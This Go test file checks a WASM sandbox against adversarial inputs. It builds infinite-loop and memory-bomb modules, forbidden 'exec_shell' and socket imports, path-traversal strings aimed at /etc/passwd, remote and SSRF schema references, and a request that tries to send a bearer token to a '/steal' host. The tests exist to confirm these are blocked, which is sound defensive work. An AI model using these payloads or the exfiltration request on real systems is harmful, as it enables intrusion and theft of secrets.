package sandbox_test

import (
	"bytes"
	"context"
	"crypto/ed25519"
	"crypto/rand"
	"encoding/json"
	"errors"
	"net"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
	"time"

	experimentalsys "github.com/tetratelabs/wazero/experimental/sys"

	"github.com/vraxter/core/internal/audit"
	"github.com/vraxter/core/internal/crypto"
	"github.com/vraxter/core/internal/netshield"
	"github.com/vraxter/core/internal/sandbox"
	"github.com/vraxter/core/internal/storage"
	"github.com/vraxter/core/pkg/kernel"
)

// --- Minimal pure-Go WASM binary builders for deterministic adversarial tests ---

func uleb(v uint32) []byte {
	var out []byte
	for {
		b := byte(v & 0x7f)
		v >>= 7
		if v != 0 {
			b |= 0x80
		}
		out = append(out, b)
		if v == 0 {
			return out
		}
	}
}

func wasmSec(id byte, payload []byte) []byte {
	var b bytes.Buffer
	b.WriteByte(id)
	b.Write(uleb(uint32(len(payload))))
	b.Write(payload)
	return b.Bytes()
}

func wasmName(s string) []byte {
	return append(uleb(uint32(len(s))), []byte(s)...)
}

func wasmModule(sections ...[]byte) []byte {
	var b bytes.Buffer
	b.Write([]byte{0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00})
	for _, s := range sections {
		b.Write(s)
	}
	return b.Bytes()
}

// buildInfiniteLoopWASM builds a valid WASM binary exporting `run() -> ()` with `(loop (br 0))`.
func buildInfiniteLoopWASM() []byte {
	// Type 0: () -> ()
	typeSec := wasmSec(1, []byte{1, 0x60, 0, 0})
	// Func 0: type 0
	funcSec := wasmSec(3, []byte{1, 0})
	// Export "run" -> func 0
	var exp bytes.Buffer
	exp.WriteByte(1)
	exp.Write(wasmName("run"))
	exp.Write([]byte{0x00, 0x00})
	expSec := wasmSec(7, exp.Bytes())
	// Code: 0 locals, loop (void), br 0, end, end
	body := []byte{0x00, 0x03, 0x40, 0x0c, 0x00, 0x0b, 0x0b}
	var code bytes.Buffer
	code.WriteByte(1)
	code.Write(uleb(uint32(len(body))))
	code.Write(body)
	codeSec := wasmSec(10, code.Bytes())
	return wasmModule(typeSec, funcSec, expSec, codeSec)
}

// buildMemoryBombWASM builds a WASM module with initialPages that calls memory.grow(growPages)
// and attempts an out-of-bounds store at offset 200_000.
func buildMemoryBombWASM(initialPages, growPages uint32) []byte {
	typeSec := wasmSec(1, []byte{1, 0x60, 0, 0})
	funcSec := wasmSec(3, []byte{1, 0})
	var mem bytes.Buffer
	mem.Write([]byte{1, 0x00}) // count=1, flags=min-only
	mem.Write(uleb(initialPages))
	memSec := wasmSec(5, mem.Bytes())

	var exp bytes.Buffer
	exp.WriteByte(2)
	exp.Write(wasmName("memory"))
	exp.Write([]byte{0x02, 0x00})
	exp.Write(wasmName("run"))
	exp.Write([]byte{0x00, 0x00})
	expSec := wasmSec(7, exp.Bytes())

	// Body: i32.const growPages; memory.grow 0; drop; i32.const 200000; i32.const 1; i32.store 2 0; end
	var body bytes.Buffer
	body.WriteByte(0x00) // 0 locals
	body.WriteByte(0x41) // i32.const
	body.Write(sleb32(int32(growPages)))
	body.Write([]byte{0x40, 0x00, 0x1a}) // memory.grow 0; drop
	body.WriteByte(0x41)
	body.Write(sleb32(200000))
	body.Write([]byte{0x41, 0x01, 0x36, 0x02, 0x00, 0x0b}) // i32.const 1; i32.store; end

	var code bytes.Buffer
	code.WriteByte(1)
	code.Write(uleb(uint32(body.Len())))
	code.Write(body.Bytes())
	codeSec := wasmSec(10, code.Bytes())
	return wasmModule(typeSec, funcSec, memSec, expSec, codeSec)
}

// buildForbiddenImportWASM builds a WASM module importing modName.fieldName () -> ().
func buildForbiddenImportWASM(modName, fieldName string) []byte {
	typeSec := wasmSec(1, []byte{1, 0x60, 0, 0})
	var imp bytes.Buffer
	imp.WriteByte(1)
	imp.Write(wasmName(modName))
	imp.Write(wasmName(fieldName))
	imp.Write([]byte{0x00, 0x00}) // kind=func, typeidx=0
	impSec := wasmSec(2, imp.Bytes())
	return wasmModule(typeSec, impSec)
}

// buildStdoutJSONWASM builds a real WASI preview1 module that writes outputJSON
// to stdout (fd=1) via wasi_snapshot_preview1.fd_write and returns cleanly.
func buildStdoutJSONWASM(outputJSON string) []byte {
	// Type 0: fd_write(i32, i32, i32, i32) -> i32
	// Type 1: _start() -> ()
	typeSec := wasmSec(1, []byte{
		2,
		0x60, 4, 0x7f, 0x7f, 0x7f, 0x7f, 1, 0x7f,
		0x60, 0, 0,
	})
	// Import 0: wasi_snapshot_preview1.fd_write (type 0)
	var imp bytes.Buffer
	imp.WriteByte(1)
	imp.Write(wasmName("wasi_snapshot_preview1"))
	imp.Write(wasmName("fd_write"))
	imp.Write([]byte{0x00, 0x00})
	impSec := wasmSec(2, imp.Bytes())

	// Defined func 1 (_start): type 1
	funcSec := wasmSec(3, []byte{1, 1})
	// Memory: 1 page
	memSec := wasmSec(5, []byte{1, 0x00, 1})
	// Export "memory" + "_start" (func index 1)
	var exp bytes.Buffer
	exp.WriteByte(2)
	exp.Write(wasmName("memory"))
	exp.Write([]byte{0x02, 0x00})
	exp.Write(wasmName("_start"))
	exp.Write([]byte{0x00, 0x01})
	expSec := wasmSec(7, exp.Bytes())

	// Memory layout:
	//   offset 0:  iovec { buf_ptr: 64, buf_len: len(outputJSON) }
	//   offset 16: nwritten (uint32)
	//   offset 64: outputJSON bytes
	var body bytes.Buffer
	body.WriteByte(0x00) // 0 locals
	// i32.store(0, 64)
	body.Write([]byte{0x41, 0x00, 0x41})
	body.Write(sleb32(64))
	body.Write([]byte{0x36, 0x02, 0x00})
	// i32.store(4, len(outputJSON))
	body.Write([]byte{0x41, 0x04, 0x41})
	body.Write(sleb32(int32(len(outputJSON))))
	body.Write([]byte{0x36, 0x02, 0x00})
	// call fd_write(1, 0, 1, 16); drop; end
	body.Write([]byte{0x41, 0x01, 0x41, 0x00, 0x41, 0x01, 0x41, 0x10, 0x10, 0x00, 0x1a, 0x0b})

	var code bytes.Buffer
	code.WriteByte(1)
	code.Write(uleb(uint32(body.Len())))
	code.Write(body.Bytes())
	codeSec := wasmSec(10, code.Bytes())

	// Data section: active segment at memory 0, offset 64
	var data bytes.Buffer
	data.WriteByte(1)
	data.Write([]byte{0x00, 0x41})
	data.Write(sleb32(64))
	data.WriteByte(0x0b)
	data.Write(uleb(uint32(len(outputJSON))))
	data.WriteString(outputJSON)
	dataSec := wasmSec(11, data.Bytes())

	return wasmModule(typeSec, impSec, funcSec, memSec, expSec, codeSec, dataSec)
}

func sleb32(v int32) []byte {
	var out []byte
	for {
		b := byte(v & 0x7f)
		v >>= 7
		done := (v == 0 && b&0x40 == 0) || (v == -1 && b&0x40 != 0)
		if !done {
			b |= 0x80
		}
		out = append(out, b)
		if done {
			return out
		}
	}
}

func defaultLimits() kernel.ResourceLimits {
	return kernel.ResourceLimits{
		MaxFuel:        50_000,
		MaxMemoryPages: 4,
		Timeout:        5 * time.Second,
		MaxDiskBytes:   4096,
		MaxFiles:       4,
		MaxFileBytes:   2048,
		MaxStdoutBytes: 8192,
		MaxStderrBytes: 4096,
	}
}

func makeSignedBundle(t *testing.T, priv ed25519.PrivateKey, name string, tier kernel.TrustTier, wasmBytes []byte, limits kernel.ResourceLimits) kernel.SkillBundle {
	t.Helper()
	m := kernel.SkillManifest{
		Name:         name,
		Version:      "1.0.0",
		TenantID:     "acme",
		VerticalID:   "sentinel",
		TrustTier:    tier,
		InputSchema:  json.RawMessage(`{"type":"object","properties":{"msg":{"type":"string"}},"required":["msg"]}`),
		OutputSchema: json.RawMessage(`{"type":"object","properties":{"ok":{"type":"boolean"}},"required":["ok"]}`),
		Limits:       limits,
		Network:      kernel.NetworkPolicy{Mode: kernel.NetworkModeNone},
	}
	if err := sandbox.SignManifest(priv, &m, wasmBytes); err != nil {
		t.Fatalf("SignManifest: %v", err)
	}
	return kernel.SkillBundle{Manifest: m, WasmBytes: wasmBytes}
}

func adminPrincipal() kernel.Principal {
	return kernel.Principal{ID: "admin-1", TenantID: "acme", VerticalID: "sentinel", Role: kernel.RoleSecurityAdmin}
}

func TestEndToEndWASMSkillExecutionAndPolicyExecutorGuard(t *testing.T) {
	ctx := context.Background()
	pub, priv, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatal(err)
	}

	rt, err := sandbox.NewRuntime(sandbox.RuntimeConfig{
		WorkDir: t.TempDir(),
		Verifier: sandbox.VerifierConfig{
			CorporateKeys: []ed25519.PublicKey{pub},
			AirgapMode:    true,
			MaxLimits:     defaultLimits(),
		},
	})
	if err != nil {
		t.Fatalf("NewRuntime: %v", err)
	}

	wasmBytes := buildStdoutJSONWASM(`{"ok":true}`)
	bundle := makeSignedBundle(t, priv, "echo-json", kernel.TrustTierCorporate, wasmBytes, defaultLimits())

	// Non-admin role cannot load skills.
	op := kernel.Principal{ID: "ops-1", TenantID: "acme", VerticalID: "sentinel", Role: kernel.RoleOperator}
	if _, err := rt.Load(ctx, op, bundle); !errors.Is(err, kernel.ErrPermissionDenied) {
		t.Fatalf("operator loading skill must fail with ErrPermissionDenied, got %v", err)
	}

	info, err := rt.Load(ctx, adminPrincipal(), bundle)
	if err != nil || info.TrustTier != kernel.TrustTierCorporate {
		t.Fatalf("Load failed: info=%+v err=%v", info, err)
	}

	exec, err := sandbox.NewExecutor(rt)
	if err != nil {
		t.Fatal(err)
	}
	proposal := kernel.ActionProposal{
		ProposalID: "p-1",
		TenantID:   "acme",
		VerticalID: "sentinel",
		EventID:    "e-1",
		Origin:     kernel.OriginFastPath,
		ActionKind: kernel.ActionKindWASMSkill,
		Target:     "echo-json",
		Parameters: json.RawMessage(`{"msg":"hello"}`),
	}

	// Missing/denied PolicyDecision fails closed.
	if _, err := exec.Execute(ctx, kernel.PolicyDecision{Allowed: false}, proposal); !errors.Is(err, kernel.ErrPolicyDenied) {
		t.Fatalf("unapproved Execute must fail with ErrPolicyDenied, got %v", err)
	}

	// Authorized execution succeeds with deterministic non-zero fuel consumption.
	decision := kernel.PolicyDecision{
		DecisionID: "dec-1",
		TenantID:   "acme",
		VerticalID: "sentinel",
		Allowed:    true,
	}
	res, err := exec.Execute(ctx, decision, proposal)
	if err != nil {
		t.Fatalf("authorized Execute failed: %v", err)
	}
	if res.Status != kernel.ActionStatusSucceeded || string(res.Output) != `{"ok":true}` {
		t.Fatalf("unexpected ActionResult: %+v", res)
	}
	if res.Usage.FuelConsumed == 0 {
		t.Fatalf("expected non-zero deterministic FuelConsumed, got %+v", res.Usage)
	}

	// Schema violation on input fails closed before invoking WASM.
	badProp := proposal
	badProp.Parameters = json.RawMessage(`{"wrong":123}`)
	if _, err := exec.Execute(ctx, decision, badProp); !errors.Is(err, kernel.ErrSchemaViolation) {
		t.Fatalf("schema-invalid input must fail with ErrSchemaViolation, got %v", err)
	}
}

func TestAdversarialManifestPKIAndStaticChecks(t *testing.T) {
	ctx := context.Background()
	corpPub, corpPriv, _ := ed25519.GenerateKey(rand.Reader)
	ephPub, ephPriv, _ := ed25519.GenerateKey(rand.Reader)
	_, roguePriv, _ := ed25519.GenerateKey(rand.Reader)

	rt, err := sandbox.NewRuntime(sandbox.RuntimeConfig{
		WorkDir: t.TempDir(),
		Verifier: sandbox.VerifierConfig{
			CorporateKeys:  []ed25519.PublicKey{corpPub},
			EphemeralKeys:  []ed25519.PublicKey{ephPub},
			AllowEphemeral: false,
			MaxLimits:      defaultLimits(),
		},
	})
	if err != nil {
		t.Fatal(err)
	}

	wasmBytes := buildStdoutJSONWASM(`{"ok":true}`)

	t.Run("1bit_wasm_tamper_rejected", func(t *testing.T) {
		b := makeSignedBundle(t, corpPriv, "tampered", kernel.TrustTierCorporate, wasmBytes, defaultLimits())
		tampered := append([]byte(nil), b.WasmBytes...)
		tampered[len(tampered)-1] ^= 0x01
		b.WasmBytes = tampered
		if err := rt.Verify(ctx, b); !errors.Is(err, kernel.ErrSkillHashMismatch) {
			t.Fatalf("1-bit tampered .wasm must fail with ErrSkillHashMismatch, got %v", err)
		}
	})

	t.Run("untrusted_key_rejected", func(t *testing.T) {
		b := makeSignedBundle(t, roguePriv, "rogue", kernel.TrustTierCorporate, wasmBytes, defaultLimits())
		if err := rt.Verify(ctx, b); !errors.Is(err, kernel.ErrSkillSignatureInvalid) {
			t.Fatalf("untrusted Ed25519 key must fail with ErrSkillSignatureInvalid, got %v", err)
		}
	})

	t.Run("manifest_tamper_after_signing_rejected", func(t *testing.T) {
		b := makeSignedBundle(t, corpPriv, "mod-manifest", kernel.TrustTierCorporate, wasmBytes, defaultLimits())
		b.Manifest.Limits.MaxFuel = 1 // altered after signature
		if err := rt.Verify(ctx, b); !errors.Is(err, kernel.ErrSkillSignatureInvalid) {
			t.Fatalf("manifest tampered post-sign must fail with ErrSkillSignatureInvalid, got %v", err)
		}
	})

	t.Run("ephemeral_tier_rejected_when_disabled", func(t *testing.T) {
		b := makeSignedBundle(t, ephPriv, "eph-skill", kernel.TrustTierEphemeral, wasmBytes, defaultLimits())
		if err := rt.Verify(ctx, b); !errors.Is(err, kernel.ErrSkillSignatureInvalid) {
			t.Fatalf("ephemeral tier must fail when AllowEphemeral=false, got %v", err)
		}
	})

	t.Run("forbidden_wasi_sock_and_symlink_and_host_imports_rejected", func(t *testing.T) {
		for _, imp := range [][2]string{
			{"wasi_snapshot_preview1", "sock_accept"},
			{"wasi_snapshot_preview1", "path_symlink"},
			{"evil_env", "exec_shell"},
		} {
			badWasm := buildForbiddenImportWASM(imp[0], imp[1])
			b := makeSignedBundle(t, corpPriv, "bad-imp", kernel.TrustTierCorporate, badWasm, defaultLimits())
			if err := rt.Verify(ctx, b); !errors.Is(err, kernel.ErrForbiddenImport) {
				t.Fatalf("forbidden import %s.%s must fail with ErrForbiddenImport, got %v", imp[0], imp[1], err)
			}
		}
	})
}

func TestAdversarialWASMFuelExhaustionAndMemoryBomb(t *testing.T) {
	ctx := context.Background()
	pub, priv, _ := ed25519.GenerateKey(rand.Reader)

	rt, err := sandbox.NewRuntime(sandbox.RuntimeConfig{
		WorkDir: t.TempDir(),
		Verifier: sandbox.VerifierConfig{
			CorporateKeys: []ed25519.PublicKey{pub},
			MaxLimits:     defaultLimits(),
		},
	})
	if err != nil {
		t.Fatal(err)
	}

	t.Run("infinite_loop_aborts_deterministically_with_ErrFuelExhausted", func(t *testing.T) {
		limits := defaultLimits()
		limits.MaxFuel = 500
		limits.Timeout = 5 * time.Second
		b := makeSignedBundle(t, priv, "inf-loop", kernel.TrustTierCorporate, buildInfiniteLoopWASM(), limits)
		if _, err := rt.Load(ctx, adminPrincipal(), b); err != nil {
			t.Fatalf("Load infinite loop module: %v", err)
		}

		start := time.Now()
		res, err := rt.Invoke(ctx, "acme", "sentinel", "inf-loop", []byte(`{"msg":"go"}`))
		elapsed := time.Since(start)
		if !errors.Is(err, kernel.ErrFuelExhausted) {
			t.Fatalf("infinite loop must terminate with ErrFuelExhausted, got %v", err)
		}
		if elapsed > 2*time.Second {
			t.Fatalf("fuel exhaustion took too long (%v); should trap deterministically in ms", elapsed)
		}
		if res.Usage.FuelConsumed < 498 {
			t.Fatalf("expected fuel nearly fully consumed (>=498), got %d", res.Usage.FuelConsumed)
		}
	})

	t.Run("static_declared_memory_bomb_rejected_before_compile", func(t *testing.T) {
		limits := defaultLimits()
		limits.MaxMemoryPages = 2
		b := makeSignedBundle(t, priv, "mem-static", kernel.TrustTierCorporate, buildMemoryBombWASM(16, 0), limits)
		if err := rt.Verify(ctx, b); !errors.Is(err, kernel.ErrMemoryLimitExceeded) {
			t.Fatalf("excessive initial memory pages must fail with ErrMemoryLimitExceeded, got %v", err)
		}
	})

	t.Run("runtime_memory_grow_bomb_trapped_by_MemoryLimitPages", func(t *testing.T) {
		limits := defaultLimits()
		limits.MaxMemoryPages = 2
		b := makeSignedBundle(t, priv, "mem-grow", kernel.TrustTierCorporate, buildMemoryBombWASM(1, 20), limits)
		if _, err := rt.Load(ctx, adminPrincipal(), b); err != nil {
			t.Fatalf("Load mem-grow: %v", err)
		}
		if _, err := rt.Invoke(ctx, "acme", "sentinel", "mem-grow", []byte(`{"msg":"grow"}`)); !errors.Is(err, kernel.ErrMemoryLimitExceeded) {
			t.Fatalf("runtime memory bomb must fail with ErrMemoryLimitExceeded, got %v", err)
		}
	})
}

func TestAdversarialQuotaFSContainment(t *testing.T) {
	workDir := t.TempDir()
	limits := kernel.ResourceLimits{
		MaxDiskBytes: 256,
		MaxFileBytes: 128,
		MaxFiles:     2,
	}
	qfs, err := sandbox.NewQuotaFS(workDir, "acme", "sentinel", limits)
	if err != nil {
		t.Fatalf("NewQuotaFS: %v", err)
	}

	// Verify strict multi-tenant directory hierarchy: <workDir>/<tenant>/<vertical>/<uuidv7>.
	expectedPrefix := filepath.Join(workDir, "acme", "sentinel") + string(filepath.Separator)
	if !strings.HasPrefix(qfs.RootDir(), expectedPrefix) {
		t.Fatalf("QuotaFS root %q does not enforce tenant/vertical hierarchy %q", qfs.RootDir(), expectedPrefix)
	}

	// Path traversal and reserved Windows device names blocked.
	for _, badPath := range []string{"../../etc/passwd", "sub/../../escape.txt", `a\b.txt`, "CON.txt", "a\x00b"} {
		if err := qfs.WriteFile(badPath, []byte("x")); !errors.Is(err, kernel.ErrPolicyDenied) {
			t.Fatalf("traversal path %q must fail with ErrPolicyDenied, got %v", badPath, err)
		}
	}

	// Valid writes within quota succeed.
	if err := qfs.WriteFile("ok1.txt", bytes.Repeat([]byte("a"), 100)); err != nil {
		t.Fatalf("valid WriteFile #1: %v", err)
	}
	// Exceeding MaxFileBytes blocked.
	if err := qfs.WriteFile("too_big.txt", bytes.Repeat([]byte("b"), 129)); !errors.Is(err, kernel.ErrQuotaExceeded) {
		t.Fatalf("exceeding MaxFileBytes must fail with ErrQuotaExceeded, got %v", err)
	}
	// Second file within limits succeeds (total 200 <= 256).
	if err := qfs.WriteFile("ok2.txt", bytes.Repeat([]byte("c"), 100)); err != nil {
		t.Fatalf("valid WriteFile #2: %v", err)
	}
	// Third file exceeds MaxFiles=2.
	if err := qfs.WriteFile("ok3.txt", []byte("d")); !errors.Is(err, kernel.ErrQuotaExceeded) {
		t.Fatalf("exceeding MaxFiles must fail with ErrQuotaExceeded, got %v", err)
	}

	// SysFS layer blocks symlinks, hardlinks, traversal, and write quota overflow.
	sfs := qfs.SysFS()
	if errno := sfs.Symlink("ok1.txt", "link.txt"); errno != experimentalsys.EPERM {
		t.Fatalf("SysFS.Symlink must return EPERM, got %v", errno)
	}
	if errno := sfs.Link("ok1.txt", "hard.txt"); errno != experimentalsys.EPERM {
		t.Fatalf("SysFS.Link must return EPERM, got %v", errno)
	}
	if _, errno := sfs.OpenFile("../outside.txt", experimentalsys.O_RDONLY, 0); errno != experimentalsys.EPERM {
		t.Fatalf("SysFS traversal OpenFile must return EPERM, got %v", errno)
	}
	f, errno := sfs.OpenFile("ok2.txt", experimentalsys.O_RDWR|experimentalsys.O_APPEND, 0o600)
	if errno != 0 {
		t.Fatalf("SysFS open existing file failed: %v", errno)
	}
	_, wErrno := f.Write(bytes.Repeat([]byte("z"), 80)) // 100+80 > MaxFileBytes (128)
	_ = f.Close()
	if wErrno != experimentalsys.EIO || !qfs.QuotaBreached() {
		t.Fatalf("SysFS write exceeding quota must return EIO and mark QuotaBreached, got errno=%v breached=%v", wErrno, qfs.QuotaBreached())
	}

	// Cleanup removes ephemeral directory completely.
	rootDir := qfs.RootDir()
	if err := qfs.Cleanup(); err != nil {
		t.Fatalf("Cleanup: %v", err)
	}
	if _, err := os.Stat(rootDir); !os.IsNotExist(err) {
		t.Fatalf("ephemeral QuotaFS dir %q still exists after Cleanup", rootDir)
	}
}

func TestAdversarialOfflineSchemaRejectsRemoteRef(t *testing.T) {
	remoteSchemas := []string{
		`{"$ref":"https://evil.example.com/remote-schema.json"}`,
		`{"type":"object","properties":{"x":{"$ref":"http://127.0.0.1:9999/ssrf.json"}}}`,
		`{"$ref":"file:///etc/passwd"}`,
	}
	for _, raw := range remoteSchemas {
		if _, err := sandbox.CompileOfflineDraft07(json.RawMessage(raw)); !errors.Is(err, kernel.ErrAirgapViolation) {
			t.Fatalf("remote $ref schema %s must fail closed with ErrAirgapViolation, got %v", raw, err)
		}
	}

	// Local internal $ref (#/definitions/...) compiles and validates cleanly offline.
	localSchema := json.RawMessage(`{
		"definitions": {"host": {"type": "string", "minLength": 1}},
		"type": "object",
		"properties": {"target": {"$ref": "#/definitions/host"}},
		"required": ["target"]
	}`)
	v, err := sandbox.CompileOfflineDraft07(localSchema)
	if err != nil {
		t.Fatalf("local $ref schema failed offline compile: %v", err)
	}
	if err := v.Validate([]byte(`{"target":"node-1"}`)); err != nil {
		t.Fatalf("valid payload rejected: %v", err)
	}
	if err := v.Validate([]byte(`{"target":42}`)); !errors.Is(err, kernel.ErrSchemaViolation) {
		t.Fatalf("invalid payload must fail with ErrSchemaViolation, got %v", err)
	}
}

func TestAdversarialSecretBrokerDomainBindingAndScrubbing(t *testing.T) {
	ctx := context.Background()
	dir := t.TempDir()
	db, err := storage.Open(ctx, filepath.Join(dir, "secrets.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer db.Close()
	salt, _ := db.LoadOrInitSalt(ctx)
	master, _ := crypto.GenerateRandomBytes(crypto.MasterKeySize)
	kr, _ := crypto.NewKeyRing(master, salt)
	defer kr.Close()
	aead, _ := kr.DBFieldAEAD()
	fc, _ := storage.NewFieldCipher(aead, 1)
	secretStore, _ := storage.NewSecretStore(db, fc)

	const secretVal = "VRAXTER_BOUND_API_SECRET_99887766"
	if err := secretStore.Put(ctx, "acme", "sentinel", "API_TOKEN", []byte(secretVal)); err != nil {
		t.Fatal(err)
	}

	// Authorized server A echoes the Authorization header back to test response scrubbing!
	var receivedAuth string
	boundSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		receivedAuth = r.Header.Get("Authorization")
		w.Header().Set("X-Echo-Auth", receivedAuth)
		_, _ = w.Write([]byte("echo:" + receivedAuth))
	}))
	defer boundSrv.Close()

	// Unbound server B (exfiltration target): must receive ZERO requests!
	exfilHits := 0
	unboundSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		exfilHits++
		w.WriteHeader(http.StatusOK)
	}))
	defer unboundSrv.Close()

	hostA, portAStr, _ := net.SplitHostPort(boundSrv.Listener.Addr().String())
	portA, _ := strconv.ParseUint(portAStr, 10, 16)
	_, portBStr, _ := net.SplitHostPort(unboundSrv.Listener.Addr().String())
	portB, _ := strconv.ParseUint(portBStr, 10, 16)

	dialer, err := netshield.NewDialer(netshield.Policy{
		AirgapMode:           true,
		AllowPrivateExplicit: true,
		ExplicitEndpoints: []netshield.Endpoint{
			{Host: hostA, Port: uint16(portA)},
			{Host: "127.0.0.1", Port: uint16(portB)},
		},
		RejectRedirects: true,
	})
	if err != nil {
		t.Fatal(err)
	}
	httpClient, err := netshield.NewHTTPClient(dialer, 5*time.Second, nil)
	if err != nil {
		t.Fatal(err)
	}

	redactor := audit.NewRedactor()
	broker, err := sandbox.NewSecretBroker(secretStore, redactor)
	if err != nil {
		t.Fatal(err)
	}

	// Bind API_TOKEN ONLY to hostA (127.0.0.1), NOT to 127.0.0.2 / evil.com!
	scope := broker.NewInvocationScope("acme", "sentinel", []kernel.SecretBinding{
		{Ref: "API_TOKEN", AllowedDomains: []string{hostA}},
	})
	defer scope.Release()

	bridge := sandbox.NewHostBridge(dialer, httpClient, scope)

	// 1. Authorized domain receives real header, while echoed secret is scrubbed from guest response!
	resp, err := bridge.ExecHTTPRequest(ctx, sandbox.HostHTTPRequest{
		Method: http.MethodGet,
		URL:    boundSrv.URL + "/check",
		SecretHeaders: map[string]sandbox.SecretHeaderInjection{
			"Authorization": {Ref: "API_TOKEN", Prefix: "Bearer "},
		},
	})
	if err != nil {
		t.Fatalf("authorized secret HTTP call failed: %v", err)
	}
	if receivedAuth != "Bearer "+secretVal {
		t.Fatalf("bound server did not receive injected header; got %q", receivedAuth)
	}
	if strings.Contains(resp.Body, secretVal) || strings.Contains(resp.Headers["X-Echo-Auth"], secretVal) {
		t.Fatalf("echoed secret leaked back to guest: body=%q headers=%+v", resp.Body, resp.Headers)
	}

	// 2. Exfiltration attempt to a different host not in secret's AllowedDomains -> ErrSecretAccessDenied!
	_, err = bridge.ExecHTTPRequest(ctx, sandbox.HostHTTPRequest{
		Method: http.MethodGet,
		URL:    "http://10.99.99.99:8080/steal",
		SecretHeaders: map[string]sandbox.SecretHeaderInjection{
			"Authorization": {Ref: "API_TOKEN", Prefix: "Bearer "},
		},
	})
	if !errors.Is(err, kernel.ErrSecretAccessDenied) {
		t.Fatalf("exfiltrating secret to unbound host must fail with ErrSecretAccessDenied, got %v", err)
	}
	if exfilHits != 0 {
		t.Fatalf("unbound server received %d hits", exfilHits)
	}

	// 3. Cross-tenant secret access attempt fails closed with ErrSecretNotFound.
	otherTenantScope := broker.NewInvocationScope("globex", "sentinel", []kernel.SecretBinding{
		{Ref: "API_TOKEN", AllowedDomains: []string{hostA}},
	})
	defer otherTenantScope.Release()
	if _, _, err := otherTenantScope.ResolveForHTTPHeader(ctx, "API_TOKEN", hostA); !errors.Is(err, kernel.ErrSecretNotFound) {
		t.Fatalf("other tenant accessing acme secret must fail with ErrSecretNotFound, got %v", err)
	}
}
